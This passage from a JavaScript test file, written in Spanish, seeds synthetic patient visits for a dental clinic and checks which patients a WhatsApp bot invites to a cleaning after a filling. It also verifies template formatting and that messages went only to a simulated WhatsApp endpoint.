sv3({ id: 'r3', fecha: '2026-06-10', paciente: 'Memo Extraccion', celular: '72033333', estado: 'Atendido', servicios: srv('Extracción') });
sv3({ id: 'r4a', fecha: '2026-06-01', paciente: 'Nora Limpieza Y Caries', celular: '72044444', estado: 'Atendido', servicios: srv('Limpieza dental') });
sv3({ id: 'r4b', fecha: '2026-09-01', paciente: 'Nora Limpieza Y Caries', celular: '72044444', estado: 'Atendido', servicios: srv('Restauración de carie') });
sv3({ id: 'r5', fecha: '2025-01-10', paciente: 'Oto Caries Vieja', celular: '72055555', estado: 'Atendido', servicios: srv('Restauración de carie') });
const C3 = s3.ctx.botCandidatos('2026-12-16', s3.ctx.botCfgLeer()).filter(c => c.tipo === 'control');
OK('13 caries: Kiko y Lola (se arreglaron una caries hace 6 meses) reciben la invitación a la limpieza', JSON.stringify(C3.map(c => c.paciente).sort()) === JSON.stringify(['Kiko Caries', 'Lola Restauracion']) && C3.every(c => c.regla === 'limpieza' && c.plantilla === 'limpieza' && c.vars[1] === '6 meses' && c.vars[2] === 'tu curación'), C3.map(c => [c.paciente, c.regla, c.vars]));
OK('13 caries: no Memo (extracción), no Oto (muy vieja), y Nora todavía no (la caries de septiembre corre los 6 meses)', !C3.some(c => /Memo|Oto|Nora/.test(c.paciente)));
OK('ninguna plantilla salió con variables o botones de más o de menos', malArmadas.length === 0, malArmadas);
OK('sin salir a la red: todo fue al WhatsApp simulado', enviados.every(e => /^https:\/\/graph\.facebook\.com\//.test(e.url)));
console.log(fallas ? 'FALLAS ' + fallas : 'TODO OK'); process.exit(fallas ? 1 : 0);
